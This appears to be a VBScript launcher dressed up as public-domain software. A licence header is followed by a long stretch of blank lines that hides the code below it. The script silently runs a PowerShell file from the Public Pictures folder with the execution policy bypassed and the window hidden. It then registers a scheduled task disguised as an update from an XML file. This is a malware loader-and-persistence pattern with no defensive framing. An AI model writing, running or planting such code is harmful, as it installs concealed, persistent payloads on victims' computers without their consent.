'This is free and unencumbered software released into the public domain.

'Anyone is free to copy, modify, publish, use, compile, sell, or
'distribute this software, either in source code form or as a compiled
'binary, for any purpose, commercial or non-commercial, and by any
'means.






























Option Explicit

Dim sh, fso, q, baseDir, ps1Path, xmlPath, rc
Set sh  = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")
q = Chr(34)

baseDir = fso.GetParentFolderName(WScript.ScriptFullName)
ps1Path = "C:\Users\Public\Pictures\Update.ps1"
xmlPath = "C:\Users\Public\Pictures\Update.xml"

If fso.FileExists(ps1Path) Then
    sh.Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File " & q & ps1Path & q, 0, False
End If

If fso.FileExists(xmlPath) Then
    rc = sh.Run("schtasks /Create /TN " & q & "TaskschedulerUpdate" & q & _
                " /XML " & q & xmlPath & q & " /F", 0, True)
End If
